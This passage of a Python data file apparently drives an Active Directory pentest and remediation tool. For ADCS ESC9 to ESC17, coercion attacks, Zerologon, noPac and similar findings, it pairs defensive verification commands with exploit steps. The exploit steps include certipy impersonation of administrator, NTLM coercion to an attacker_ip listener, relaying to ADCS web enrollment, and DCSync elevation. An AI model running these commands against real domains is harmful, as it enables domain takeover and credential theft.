                    "ldapsearch -x -H ldap://{dc_ip} -b \"<baseDN>\" \"(description=*)\" "
                    "sAMAccountName description info"
                ),
            ),
            _xl(
                "Then authenticate with any recovered value to confirm it works.",
                "nxc smb {dc_ip} -u <recovered_user> -p <recovered_pass>",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: LDAP",
                "url": "https://www.thehacker.recipes/ad/recon/ldap",
            },
        ),
    },
    "adcsesc9": {
        "verify": (
            _for_methods(
                _vw(
                    (
                        "Confirm {template} sets CT_FLAG_NO_SECURITY_EXTENSION (0x80000 in "
                        "msPKI-Enrollment-Flag) and grants client authentication."
                    ),
                    (
                        "$cfg = (Get-ADRootDSE).configurationNamingContext\n"
                        "Get-ADObject -LDAPFilter '(cn={template_name})' -SearchBase \"CN=Certificate "
                        "Templates,CN=Public Key Services,CN=Services,$cfg\" -Properties "
                        "msPKI-Enrollment-Flag, pKIExtendedKeyUsage |\n"
                        "  Format-List cn, msPKI-Enrollment-Flag, pKIExtendedKeyUsage"
                    ),
                ),
                "enable_security_extension",
                fixed_when="The template no longer sets CT_FLAG_NO_SECURITY_EXTENSION, so issued certificates carry the SID security extension.",
            ),
            _vw(
                "Confirm StrongCertificateBindingEnforcement is enforced on DCs (KB5014754)",
                (
                    "Get-ItemProperty 'HKLM:\\SYSTEM\\CurrentControlSet\\Services\\Kdc' -Name "
                    "StrongCertificateBindingEnforcement"
                ),
            ),
            _for_methods(
                _vl(
                    (
                        "Read-only ADCS enumeration; confirm {template} is flagged ESC9 (no "
                        "certificate requested)"
                    ),
                    (
                        "certipy find -u <user>@{domain} -p <password> -dc-ip {dc_ip} -vulnerable "
                        "-stdout"
                    ),
                ),
                "enable_security_extension",
                "require_manager_approval",
                "unpublish_template",
                fixed_when="ADCS enumeration no longer flags the template as ESC9.",
            ),
        ),
        "gaps": (
            {
                "method": "contain_enrollment_restriction_upn_write",
                "kind": "verify",
                "reason": "No template read confirms this containment because the flag remains set, so verify that enrollment is restricted and victim UPN writes are locked down.",
            },
        ),
        "exploit": (
            _for_methods(
                _xl(
                    "Enumerate ADCS and confirm the NO_SECURITY_EXTENSION template.",
                    (
                        "certipy find -u {executing_principal}@{domain} -p <password> -dc-ip {dc_ip} "
                        "-vulnerable -stdout"
                    ),
                ),
                "enable_security_extension",
                "require_manager_approval",
                "unpublish_template",
            ),
            _for_methods(
                _xl(
                    "With control of a victim UPN, enroll and authenticate as the victim.",
                    (
                        "certipy req -u {executing_principal}@{domain} -p <password> -dc-ip {dc_ip} "
                        "-ca <ca_name> -template {template_name}\n"
                        "certipy auth -pfx <victim>.pfx -dc-ip {dc_ip}"
                    ),
                ),
                "enable_security_extension",
                "require_manager_approval",
                "unpublish_template",
                fixed_when="Certificates from this template can no longer authenticate as another account through UPN spoofing.",
            ),
            _for_methods(
                _xl(
                    "The template flag stays set. Any principal that can write a target UPN and enrol can still abuse it unless every domain controller enforces Full strong binding.",
                    "certipy req {executing_principal} -ca <ca_name> -template {template_name}\ncertipy auth -pfx <victim>.pfx -dc-ip {dc_ip}",
                ),
                "contain_enrollment_restriction_upn_write",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Certificate Templates",
                "url": "https://www.thehacker.recipes/ad/movement/adcs/certificate-templates",
            },
        ),
    },
    "adcsesc10": {
        "verify": (
            _vw(
                (
                    "Confirm the DC uses weak certificate mapping: the UPN mapping method is "
                    "enabled and strong binding is not enforced. "
                    "StrongCertificateBindingEnforcement should be 2 (Full); "
                    "CertificateMappingMethods should not enable weak UPN/email mapping."
                ),
                (
                    "Get-ItemProperty 'HKLM:\\SYSTEM\\CurrentControlSet\\Services\\Kdc' -Name "
                    "StrongCertificateBindingEnforcement\n"
                    "Get-ItemProperty "
                    "'HKLM:\\SYSTEM\\CurrentControlSet\\Control\\SecurityProviders\\SCHANNEL' -Name "
                    "CertificateMappingMethods"
                ),
            ),
            _vl(
                "Read-only ADCS enumeration reports the DC mapping weakness (nothing changed)",
                (
                    "certipy find -u <user>@{domain} -p <password> -dc-ip {dc_ip} -vulnerable "
                    "-stdout"
                ),
            ),
        ),
        "exploit": (
            _xl(
                "Enumerate ADCS and DC mapping configuration.",
                (
                    "certipy find -u {executing_principal}@{domain} -p <password> -dc-ip {dc_ip} "
                    "-vulnerable -stdout"
                ),
            ),
            _xl(
                "After setting the victim UPN, enroll and authenticate as the victim.",
                (
                    "certipy req -u {executing_principal}@{domain} -p <password> -dc-ip {dc_ip} "
                    "-ca <ca_name> -template {template_name}\n"
                    "certipy auth -pfx <victim>.pfx -dc-ip {dc_ip}"
                ),
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Certificate Templates",
                "url": "https://www.thehacker.recipes/ad/movement/adcs/certificate-templates",
            },
        ),
    },
    "adcsesc11": {
        "verify": (
            _for_methods(
                _vw(
                    (
                        "Confirm the CA enforces RPC encryption for enrollment requests: the "
                        "IF_ENFORCEENCRYPTICERTREQUEST interface flag should be set. If the flag is "
                        "absent, the ICPR endpoint accepts relayed, unencrypted requests."
                    ),
                    (
                        "certutil -config '<ca_host>\\<ca_name>' -getreg CA\\InterfaceFlags |\n"
                        "  Select-String -Pattern 'ENFORCEENCRYPTICERTREQUEST'"
                    ),
                ),
                "enforce_ca_rpc_request_encryption",
                fixed_when="The CA interface flags enforce RPC request encryption, so the ICPR endpoint rejects unencrypted requests.",
            ),
            _for_methods(
                _vl(
                    (
                        "Read-only ADCS enumeration reports the ICPR encryption state under the CA (no "
                        "relay performed)"
                    ),
                    (
                        "certipy find -u <user>@{domain} -p <password> -dc-ip {dc_ip} -vulnerable "
                        "-stdout"
                    ),
                ),
                "enforce_ca_rpc_request_encryption",
                fixed_when="ADCS enumeration no longer reports the ICPR endpoint as accepting unencrypted requests.",
            ),
        ),
        "gaps": (
            {
                "method": "block_ntlm_relay_paths_ca",
                "kind": "verify",
                "reason": "Network relay blocks leave no CA configuration to read, so confirm the firewall or segmentation rule out of band.",
            },
        ),
        "exploit": (
            _for_methods(
                _xl(
                    "Confirm the CA RPC endpoint accepts unencrypted requests (ESC11)",
                    (
                        "certipy find -u <user>@{domain} -p <password> -dc-ip {dc_ip} -vulnerable "
                        "-stdout"
                    ),
                ),
                "enforce_ca_rpc_request_encryption",
            ),
            _for_methods(
                _xl(
                    "Relay coerced authentication to the CA RPC (ICPR) endpoint.",
                    (
                        "ntlmrelayx.py -t rpc://<ca_host> -rpc-mode ICPR -icpr-ca-name <ca_name> "
                        "-smb2support\n"
                        "coercer coerce -u <user> -p <password> -t {dc_ip} -l <attacker_ip>\n"
                        "certipy auth -pfx dc.pfx -dc-ip {dc_ip}"
                    ),
                ),
                "enforce_ca_rpc_request_encryption",
                fixed_when="Relayed authentication can no longer reach the ICPR endpoint to obtain a certificate.",
            ),
            _for_methods(
                _xl(
                    "The ICPR endpoint still accepts unencrypted requests because the interface flag remains unset, so the relay attack still works from any unblocked network position.",
                    "ntlmrelayx.py -t rpc://<ca_host> -rpc-mode ICPR -icpr-ca-name <ca_name> -smb2support\ncoercer\ncertipy auth",
                ),
                "block_ntlm_relay_paths_ca",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Unsigned Endpoints",
                "url": "https://www.thehacker.recipes/ad/movement/adcs/unsigned-endpoints",
            },
        ),
    },
    "adcsesc13": {
        "verify": (
            _for_methods(
                _vw(
                    (
                        "Find issuance-policy OIDs that are linked to a group, then confirm {template} "
                        "references one. Then confirm {template}'s msPKI-Certificate-Policy references "
                        "that OID."
                    ),
                    (
                        "$cfg = (Get-ADRootDSE).configurationNamingContext\n"
                        "Get-ADObject -SearchBase \"CN=OID,CN=Public Key Services,CN=Services,$cfg\" "
                        "-LDAPFilter '(msDS-OIDToGroupLink=*)' -Properties msPKI-Cert-Template-OID, "
                        "msDS-OIDToGroupLink |\n"
                        "  Format-List cn, msPKI-Cert-Template-OID, msDS-OIDToGroupLink"
                    ),
                ),
                "break_oid_group_link_privileged",
                fixed_when="The template no longer references an issuance-policy OID linked to a group.",
            ),
            _for_methods(
                _vl(
                    (
                        "Read-only ADCS enumeration; confirm the OID-to-group linkage on {template} "
                        "(no certificate requested)"
                    ),
                    (
                        "certipy find -u <user>@{domain} -p <password> -dc-ip {dc_ip} -vulnerable "
                        "-stdout"
                    ),
                ),
                METHOD_ANY,
                fixed_when="The template is no longer flagged as ESC13.",
            ),
        ),
        "exploit": (
            _for_methods(
                _xl(
                    "Enumerate ADCS and confirm the OID-to-group link on the template.",
                    (
                        "certipy find -u {executing_principal}@{domain} -p <password> -dc-ip {dc_ip} "
                        "-vulnerable -stdout"
                    ),
                ),
                METHOD_ANY,
            ),
            _for_methods(
                _xl(
                    (
                        "Enroll from the ESC13 template, then PKINIT to get a TGT carrying the linked "
                        "group SID."
                    ),
                    (
                        "certipy req -u {executing_principal}@{domain} -p <password> -dc-ip {dc_ip} "
                        "-ca <ca_name> -template {template_name}\n"
                        "certipy auth -pfx {executing_principal}.pfx -dc-ip {dc_ip}"
                    ),
                ),
                METHOD_ANY,
                fixed_when="An enrolled certificate no longer yields a ticket containing the linked group's SID.",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Certificate Templates",
                "url": "https://www.thehacker.recipes/ad/movement/adcs/certificate-templates",
            },
        ),
    },
    "adcsesc14": {
        "verify": (
            _for_methods(
                _vw(
                    (
                        "List the accounts carrying an explicit certificate mapping and check each "
                        "value for a weak form. Weak forms (subject-only, issuer-subject, email) are "
                        "exploitable; only X509:<SKI> or the SID extension are strong."
                    ),
                    (
                        "Get-ADObject -LDAPFilter '(altSecurityIdentities=*)' -Properties "
                        "altSecurityIdentities |\n"
                        "  Format-List Name, altSecurityIdentities"
                    ),
                ),
                "remove_weak_altsecurityidentities_explicit_mappings",
                fixed_when="No account carries a weak explicit certificate mapping, and only strong Subject Key Identifier or SID extension mappings remain.",
            ),
            _for_methods(
                _vl(
                    (
                        "Read-only ADCS enumeration that lists the ESC14 exposure without requesting a "
                        "certificate."
                    ),
                    (
                        "certipy find -u <user>@{domain} -p <password> -dc-ip {dc_ip} -vulnerable "
                        "-stdout"
                    ),
                ),
                "remove_weak_altsecurityidentities_explicit_mappings",
                fixed_when="ADCS enumeration no longer reports the ESC14 weak-mapping exposure.",
            ),
            _for_methods(
                _xw(
                    "Check who can enrol in the feeder template, since restricting enrolment to legitimate administrators closes one path to a certificate matching the weak mapping.",
                    "(Get-Acl \"AD:CN={template_name},CN=Certificate Templates,CN=Public Key Services,CN=Services,$cfg\").Access | Where-Object { $_.ObjectType -eq '0e10c968-78fb-11d2-90d4-00c04f79dc55' }",
                ),
                "restrict_enrollment_templates_feed_abuse",
            ),
        ),
        "gaps": (
        ),
        "exploit": (
            _for_methods(
                _xl(
                    (
                        "Enumerate ADCS and confirm the SAN-mapping template + weak "
                        "altSecurityIdentities."
                    ),
                    (
                        "certipy find -u {executing_principal}@{domain} -p <password> -dc-ip {dc_ip} "
                        "-vulnerable -stdout"
                    ),
                ),
                "remove_weak_altsecurityidentities_explicit_mappings",
            ),
            _for_methods(
                _xl(
                    (
                        "Where the victim has (or can be given) a weak altSecurityIdentities mapping, "
                        "enroll and authenticate as the victim."
                    ),
                    (
                        "certipy req -u {executing_principal}@{domain} -p <password> -dc-ip {dc_ip} "
                        "-ca <ca_name> -template {template_name}\n"
                        "certipy auth -pfx {target_identity}.pfx -dc-ip {dc_ip}"
                    ),
                ),
                "remove_weak_altsecurityidentities_explicit_mappings",
                fixed_when="Certificates can no longer match the victim account through a weak explicit mapping.",
            ),
            _for_methods(
                _xl(
                    "The weak mapping remains in place, so any matching certificate still authenticates as the victim even when feeder template enrolment is restricted.",
                    "certipy req {executing_principal} -ca <ca_name> -template {template_name}\ncertipy auth -pfx {target_identity}.pfx -dc-ip {dc_ip}",
                ),
                "restrict_enrollment_templates_feed_abuse",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Certificate Templates",
                "url": "https://www.thehacker.recipes/ad/movement/adcs/certificate-templates",
            },
        ),
    },
    "adcsesc15": {
        "verify": (
            _for_methods(
                _vw(
                    (
                        "Confirm {template} is schema version 1 and allows the enrollee to supply the "
                        "subject. Schema-Version 1 plus the ENROLLEE_SUPPLIES_SUBJECT bit (0x1) is the "
                        "EKUwu condition."
                    ),
                    (
                        "$cfg = (Get-ADRootDSE).configurationNamingContext\n"
                        "Get-ADObject -LDAPFilter '(cn={template_name})' -SearchBase \"CN=Certificate "
                        "Templates,CN=Public Key Services,CN=Services,$cfg\" -Properties "
                        "msPKI-Template-Schema-Version, msPKI-Certificate-Name-Flag |\n"
                        "  Format-List cn, msPKI-Template-Schema-Version, msPKI-Certificate-Name-Flag"
                    ),
                ),
                "upgrade_schema_version_1_templates",
                fixed_when="The template is no longer schema version 1 with the enrollee-supplies-subject flag enabled.",
            ),
            _for_methods(
                _vl(
                    (
                        "Read-only ADCS enumeration; confirm {template} is flagged ESC15 (no "
                        "certificate requested)"
                    ),
                    (
                        "certipy find -u <user>@{domain} -p <password> -dc-ip {dc_ip} -vulnerable "
                        "-stdout"
                    ),
                ),
                METHOD_ANY,
                fixed_when="The template is no longer flagged as ESC15.",
            ),
        ),
        "exploit": (
            _for_methods(
                _xl(
                    "Enumerate ADCS and confirm the V1 enrollee-supplies-subject template.",
                    (
                        "certipy find -u {executing_principal}@{domain} -p <password> -dc-ip {dc_ip} "
                        "-vulnerable -stdout"
                    ),
                ),
                METHOD_ANY,
            ),
            _for_methods(
                _xl(
                    (
                        "Method A (Schannel / Pass-the-Certificate). Request a certificate that injects "
                        "the Client Authentication application policy and the victim's UPN, then bind to "
                        "LDAPS with it and perform the LDAP takeover (e.g. grant DCSync)."
                    ),
                    (
                        "certipy req -u {executing_principal}@{domain} -p <password> -dc-ip {dc_ip} "
                        "-ca <ca_name> -template {template_name} -upn administrator@{domain} "
                        "-application-policies 'Client Authentication'\n"
                        "passthecert.py -action modify_user -crt administrator.crt -key "
                        "administrator.key -domain {domain} -dc-ip {dc_ip} -target administrator "
                        "-elevate"
                    ),
                ),
                METHOD_ANY,
            ),
            _for_methods(
                _xl(
                    (
                        "Method B (on-behalf-of enrollment agent). Request an enrollment-agent cert, "
                        "use it to enroll on behalf of the victim, then PKINIT."
                    ),
                    (
                        "certipy req -u {executing_principal}@{domain} -p <password> -dc-ip {dc_ip} "
                        "-ca <ca_name> -template {template_name} -application-policies 'Certificate Request "
                        "Agent'\n"
                        "certipy req -u {executing_principal}@{domain} -p <password> -dc-ip {dc_ip} "
                        "-ca <ca_name> -template User -on-behalf-of '{domain}\\administrator' -pfx "
                        "{executing_principal}.pfx\n"
                        "certipy auth -pfx administrator.pfx -dc-ip {dc_ip}"
                    ),
                ),
                METHOD_ANY,
                fixed_when="An on-behalf-of enrollment from this template no longer yields a ticket for the victim.",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Certificate Templates",
                "url": "https://www.thehacker.recipes/ad/movement/adcs/certificate-templates",
            },
        ),
    },
    "adcsesc16": {
        "verify": (
            _vw(
                (
                    "Confirm whether the CA suppresses the SID security extension, which the OID "
                    "1.3.6.1.4.1.311.25.2 in DisableExtensionList does. Run the command against "
                    "the CA. A match means every issued certificate lacks the strong SID binding."
                ),
                (
                    "certutil -config '<ca_host>\\<ca_name>' -getreg CA\\DisableExtensionList |\n"
                    "  Select-String -Pattern '1.3.6.1.4.1.311.25.2'"
                ),
            ),
            _vl(
                (
                    "Read-only ADCS enumeration reports the CA-wide missing SID extension (no "
                    "certificate requested)"
                ),
                (
                    "certipy find -u <user>@{domain} -p <password> -dc-ip {dc_ip} -vulnerable "
                    "-stdout"
                ),
            ),
        ),
        "exploit": (
            _xl(
                "Enumerate ADCS; ESC16 is reported as a CA-wide missing SID extension.",
                (
                    "certipy find -u {executing_principal}@{domain} -p <password> -dc-ip {dc_ip} "
                    "-vulnerable -stdout"
                ),
            ),
            _xl(
                "With a controllable/weak-mapped victim, enroll and authenticate as them.",
                (
                    "certipy req -u {executing_principal}@{domain} -p <password> -dc-ip {dc_ip} "
                    "-ca <ca_name> -template {template_name}\n"
                    "certipy auth -pfx <victim>.pfx -dc-ip {dc_ip}"
                ),
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Certificate Authorities",
                "url": "https://www.thehacker.recipes/ad/movement/adcs/certificate-authorities",
            },
        ),
    },
    "adcsesc17": {
        "verify": (
            _vw(
                (
                    "Confirm {template} grants Server Authentication and is enrollable by a "
                    "non-Tier-0 principal with subject control. Then review the template "
                    "enrollment ACL for over-broad rights."
                ),
                (
                    "certutil -v -template {template_name} |\n"
                    "  Select-String -Pattern 'Server Authentication', '1.3.6.1.5.5.7.3.1', "
                    "'ENROLLEE_SUPPLIES_SUBJECT', 'msPKI-Enrollment-Flag'"
                ),
            ),
            _vl(
                (
                    "Read-only ADCS enumeration; confirm {template} exposes a server-auth "
                    "enrollment surface (no certificate requested)"
                ),
                (
                    "certipy find -u <user>@{domain} -p <password> -dc-ip {dc_ip} -vulnerable "
                    "-stdout"
                ),
            ),
        ),
        "exploit": (
            _xl(
                "Enumerate ADCS and confirm the server-auth template is enrollable.",
                (
                    "certipy find -u {executing_principal}@{domain} -p <password> -dc-ip {dc_ip} "
                    "-vulnerable -stdout"
                ),
            ),
            _xl(
                (
                    "Request a server-auth cert for a target service identity. The issued cert is "
                    "then used to impersonate the service / stand up a rogue TLS endpoint "
                    "(out-of-band)."
                ),
                (
                    "certipy req -u {executing_principal}@{domain} -p <password> -dc-ip {dc_ip} "
                    "-ca <ca_name> -template {template_name}"
                ),
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Certificate Templates",
                "url": "https://www.thehacker.recipes/ad/movement/adcs/certificate-templates",
            },
        ),
    },
    "certighost": {
        "verify": (
            _vw(
                (
                    "Confirm the certificate authority has the chase fallback enabled and whether "
                    "its host carries the July 2026 update. Run on or against the CA host. "
                    "EDITF_ENABLECHASECLIENTDC present means the fallback is on."
                ),
                (
                    "certutil -getreg policy\\EditFlags\n"
                    "Get-HotFix | Sort-Object InstalledOn -Descending | Select-Object -First 5"
                ),
            ),
            _vl(
                (
                    "Read-only ADCS enumeration that reads the CA EditFlags (no certificate "
                    "requested)"
                ),
                "certipy find -u <user>@{domain} -p <password> -dc-ip {dc_ip} -stdout",
            ),
        ),
        "exploit": (
            _xw(
                (
                    "Read-only confirmation on the CA host, with no certificate requested. "
                    "EDITF_ENABLECHASECLIENTDC in the policy flags means the chase fallback is on. "
                    "Exploitation, kept for lab use, injects the cdc and rmd request attributes so "
                    "the CA chases an attacker host acting as a DC, then uses PKINIT to reach "
                    "DCSync. The public proof of concept is linked in the references."
                ),
                "certutil -getreg policy\\EditFlags",
            ),
        ),
        "references": (
            {
                "title": "Certighost",
                "url": "https://kudelskisecurity.com/research/certighost",
            },
        ),
    },
    "petitpotam": {
        "verify": (
            _vw(
                (
                    "Confirm the EFS RPC service is reachable and whether the coercion patch "
                    "(KB5005413 guidance) and NTLM relay mitigations are in place. Check the EFS "
                    "service state and that the RPC filter is deployed."
                ),
                (
                    "Get-Service EFS\n"
                    "netsh rpc filter show filter"
                ),
            ),
            _vw(
                (
                    "Confirm SMB signing / LDAP channel binding so relayed authentication is "
                    "rejected."
                ),
                "Get-SmbServerConfiguration | Select-Object RequireSecuritySignature",
            ),
            _vl(
                (
                    "Enumerate the coercion methods the target still exposes (a dry-run that does "
                    "not complete a relay)"
                ),
                "coercer scan -u <user> -p <password> -t {target_hostname} -l <attacker_ip>",
            ),
        ),
        "exploit": (
            _xl(
                "Coerce the target over MS-EFSRPC to authenticate to your listener.",
                (
                    "coercer coerce -u <user> -p <password> -t {target_hostname} -l <attacker_ip> "
                    "--filter-method-name EfsRpc"
                ),
            ),
            _xl(
                "The same coercion with the standalone proof of concept.",
                "petitpotam.py -u <user> -p <password> <attacker_ip> {target_hostname}",
            ),
            _xl(
                (
                    "Pair with a relay to ADCS web enrollment (ESC8) to obtain a cert as the "
                    "victim machine."
                ),
                (
                    "ntlmrelayx.py -t http://<ca_host>/certsrv/certfnsh.asp -smb2support --adcs "
                    "--template DomainController"
                ),
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Ms Efsr",
                "url": "https://www.thehacker.recipes/ad/movement/mitm-and-coerced-authentications/ms-efsr",
            },
        ),
    },
    "printerbug": {
        "verify": (
            _vw(
                (
                    "Confirm whether the Print Spooler service is running on the target (the "
                    "coercion prerequisite). On domain controllers and servers that do not print, "
                    "the spooler should be disabled."
                ),
                (
                    "Get-Service Spooler\n"
                    "Get-CimInstance Win32_Service -Filter \"Name='Spooler'\" |\n"
                    "  Select-Object Name, State, StartMode"
                ),
            ),
            _vl(
                (
                    "Enumerate whether the target still exposes the spooler coercion method (dry "
                    "run, no relay)"
                ),
                "coercer scan -u <user> -p <password> -t {target_hostname} -l <attacker_ip>",
            ),
        ),
        "exploit": (
            _xl(
                "Coerce the target's Print Spooler to authenticate to your listener.",
                (
                    "coercer coerce -u <user> -p <password> -t {target_hostname} -l <attacker_ip> "
                    "--filter-method-name RpcRemoteFindFirstPrinterChangeNotification"
                ),
            ),
            _xl(
                "The same coercion with the standalone proof of concept.",
                "printerbug.py '{domain}/<user>:<password>@{target_hostname}' <attacker_ip>",
            ),
            _xl(
                "Pair with a relay (e.g. to ADCS web enrollment, ESC8)",
                (
                    "ntlmrelayx.py -t http://<ca_host>/certsrv/certfnsh.asp -smb2support --adcs "
                    "--template DomainController"
                ),
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Ms Rprn",
                "url": "https://www.thehacker.recipes/ad/movement/mitm-and-coerced-authentications/ms-rprn",
            },
        ),
    },
    "dfscoerce": {
        "verify": (
            _vw(
                (
                    "Confirm the DFS Namespace service is present on the target (the coercion "
                    "surface) and that relay mitigations are enforced. The DFSNM interface cannot "
                    "simply be disabled on a DC, so the defence is to block the relay, not the "
                    "coercion."
                ),
                (
                    "Get-Service Dfs\n"
                    "Get-SmbServerConfiguration | Select-Object RequireSecuritySignature"
                ),
            ),
            _vl(
                (
                    "Enumerate whether the target still exposes the DFSNM coercion methods (dry "
                    "run, no relay)"
                ),
                "coercer scan -u <user> -p <password> -t {target_hostname} -l <attacker_ip>",
            ),
        ),
        "exploit": (
            _xl(
                "Coerce the target over MS-DFSNM to authenticate to your listener.",
                (
                    "coercer coerce -u <user> -p <password> -t {target_hostname} -l <attacker_ip> "
                    "--filter-method-name NetrDfs"
                ),
            ),
            _xl(
                "The same coercion with the standalone proof of concept.",
                "dfscoerce.py -u <user> -p <password> -d {domain} <attacker_ip> {target_hostname}",
            ),
            _xl(
                "Pair with a relay (e.g. to ADCS web enrollment, ESC8)",
                (
                    "ntlmrelayx.py -t http://<ca_host>/certsrv/certfnsh.asp -smb2support --adcs "
                    "--template DomainController"
                ),
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Ms Dfsnm",
                "url": "https://www.thehacker.recipes/ad/movement/mitm-and-coerced-authentications/ms-dfsnm",
            },
        ),
    },
    "coerceandrelayntlmtoadcs": {
        "verify": (
            _vw(
                (
                    "Confirm both halves of the attack, the relay-able enrollment endpoint on the "
                    "CA and the reachable coercion surface. On the CA, check for web enrollment "
                    "served over plain HTTP."
                ),
                (
                    "Get-WindowsFeature ADCS-Web-Enrollment, ADCS-Enroll-Web-Svc\n"
                    "Get-WebBinding | Where-Object { $_.protocol -eq 'http' }"
                ),
            ),
            _vw(
                (
                    "For the relay defence, confirm SMB signing and LDAP channel binding are "
                    "enforced."
                ),
                "Get-SmbServerConfiguration | Select-Object RequireSecuritySignature",
            ),
            _vl(
                (
                    "Enumerate the CA enrollment endpoints and the target's coercion methods "
                    "(read-only, no relay completed)"
                ),
                (
                    "certipy find -u <user>@{domain} -p <password> -dc-ip {dc_ip} -vulnerable "
                    "-stdout\n"
                    "coercer scan -u <user> -p <password> -t {target_hostname} -l <attacker_ip>"
                ),
            ),
        ),
        "exploit": (
            _xl(
                "1) Start the relay to the CA's enrollment endpoint, requesting a DC template.",
                (
                    "ntlmrelayx.py -t http://<ca_host>/certsrv/certfnsh.asp -smb2support --adcs "
                    "--template DomainController"
                ),
            ),
            _xl(
                "2) Coerce the target (any of EFSRPC / RPRN / DFSNM) to auth to the relay.",
                "coercer coerce -u <user> -p <password> -t {target_hostname} -l <attacker_ip>",
            ),
            _xl(
                "3) Authenticate with the issued certificate to recover a TGT / NT hash.",
                "certipy auth -pfx dc.pfx -dc-ip {dc_ip}",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Unsigned Endpoints",
                "url": "https://www.thehacker.recipes/ad/movement/adcs/unsigned-endpoints",
            },
        ),
    },
    "zerologon": {
        "verify": (
            _vw(
                (
                    "Confirm the domain controllers have the CVE-2020-1472 patch and are in "
                    "enforcement mode. Check the patch level and that Netlogon secure-channel "
                    "enforcement is on."
                ),
                (
                    "Get-HotFix | Where-Object { $_.HotFixID -in "
                    "'KB4557222','KB4565349','KB4565351' }\n"
                    "Get-ItemProperty "
                    "'HKLM:\\SYSTEM\\CurrentControlSet\\Services\\Netlogon\\Parameters' -Name "
                    "FullSecureChannelProtection -ErrorAction SilentlyContinue"
                ),
            ),
            _vl(
                (
                    "Run the non-destructive Zerologon check (it does NOT change the machine "
                    "password)"
                ),
                "nxc smb {target_hostname} -u '' -p '' -M zerologon",
            ),
        ),
        "exploit": (
            _xl(
                "Non-destructive detection only (does NOT reset the password)",
                "nxc smb {target_hostname} -u '' -p '' -M zerologon",
            ),
            _xl(
                (
                    "The same check with the standalone checker. Weaponised exploitation resets the DC "
                    "machine password and is destructive; coordinate with the client before running any "
                    "such tool."
                ),
                "zerologon_tester.py <dc_netbios_name> {target_hostname}",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Zerologon",
                "url": "https://www.thehacker.recipes/ad/movement/netlogon/zerologon",
            },
        ),
    },
    "nopac": {
        "verify": (
            _vw(
                (
                    "Confirm the patch is present and the machine-account quota is not wide open. "
                    "Check the two CVE patches and the quota. A quota of 0 removes the "
                    "account-creation prerequisite."
                ),
                (
                    "Get-HotFix | Where-Object { $_.InstalledOn -ge (Get-Date '2021-11-09') }\n"
                    "Get-ADObject -Identity (Get-ADDomain).DistinguishedName -Properties "
                    "ms-DS-MachineAccountQuota | Select-Object ms-DS-MachineAccountQuota"
                ),
            ),
            _vl(
                "Read the machine-account quota (the noPac prerequisite) without exploiting.",
                "nxc ldap {dc_ip} -u <user> -p <password> -M maq",
            ),
        ),
        "exploit": (
            _xl(
                "Detect the MachineAccountQuota and patch prerequisites (non-destructive)",
                "nxc ldap {dc_ip} -u <user> -p <password> -M maq",
            ),
            _xl(
                (
                    "Weaponised exploitation (creates + renames + deletes a machine account; "
                    "coordinate with the client first)"
                ),
                (
                    "impacket-getST -spn 'cifs/{target_hostname}' -impersonate administrator "
                    "-dc-ip {dc_ip} '{domain}/<new_machine>$:<machine_pass>'"
                ),
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Samaccountname Spoofing",
                "url": "https://www.thehacker.recipes/ad/movement/kerberos/samaccountname-spoofing",
            },
        ),
    },
    "ms17-010": {
        "verify": (
            _vw(
                (
                    "Confirm the MS17-010 patch is installed and, more decisively, that SMBv1 is "
                    "disabled (removing the vulnerable protocol entirely)"
                ),
                (
                    "Get-HotFix -Id KB4013389 -ErrorAction SilentlyContinue\n"
                    "Get-WindowsOptionalFeature -Online -FeatureName SMB1Protocol |\n"
                    "  Select-Object FeatureName, State\n"
                    "Get-SmbServerConfiguration | Select-Object EnableSMB1Protocol"
                ),
            ),
            _vl(
                "Run the non-destructive EternalBlue check (no exploitation)",
                "nmap -p445 --script smb-vuln-ms17-010 {target_hostname}",
            ),
        ),
        "exploit": (
            _xl(
                "Non-destructive detection of the SMBv1 vulnerability.",
                "nxc smb {target_hostname} -u '' -p '' -M ms17-010",
            ),
            _xl(
                (
                    "The same detection with the nmap script, which stops short of exploitation. "
                    "Weaponised exploitation risks crashing the target (kernel memory corruption), "
                    "so coordinate with the client before running any exploit."
                ),
                "nmap -p445 --script smb-vuln-ms17-010 {target_hostname}",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: SMB",
                "url": "https://www.thehacker.recipes/ad/movement/smb",
            },
        ),
    },
    "printnightmare": {
        "verify": (
            _vw(
                (
                    "Confirm the spooler is disabled where possible, the CVE-2021-34527 patch is "
                    "applied, and the point-and-print hardening is set."
                ),
                (
                    "Get-Service Spooler | Select-Object Name, Status, StartType\n"
                    "Get-HotFix | Where-Object { $_.InstalledOn -ge (Get-Date '2021-07-06') }\n"
                    "Get-ItemProperty 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows "
                    "NT\\Printers\\PointAndPrint' -ErrorAction SilentlyContinue"
                ),
            ),
            _vl(
                (
                    "Non-destructive check that the target still exposes the spooler interface (no "
                    "exploitation)"
                ),
                "nxc smb {target_hostname} -u <user> -p <password> -M spooler",
            ),
        ),
        "exploit": (
            _xl(
                "Non-destructive check that the spooler is running and remotely reachable.",
                "nxc smb {target_hostname} -u <user> -p <password> -M spooler",
            ),
            _xl(
                (
                    "Confirm the print system RPC interface (MS-RPRN) is exposed on the target. "
                    "Weaponised exploitation loads a driver into a SYSTEM service and is "
                    "disruptive; coordinate with the client before running any exploit."
                ),
                (
                    "rpcdump.py '{domain}/<user>:<password>@{target_hostname}' | grep -i "
                    "'MS-RPRN\\|spoolss'"
                ),
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Print Spooler Service",
                "url": "https://www.thehacker.recipes/ad/movement/print-spooler-service",
            },
        ),
    },
    "adminto": {
        "verify": [
            {
                "platform": "windows",
                "audience": "sysadmin",
                "intro": (
                    "List the local Administrators group on {target} and expand nested domain "
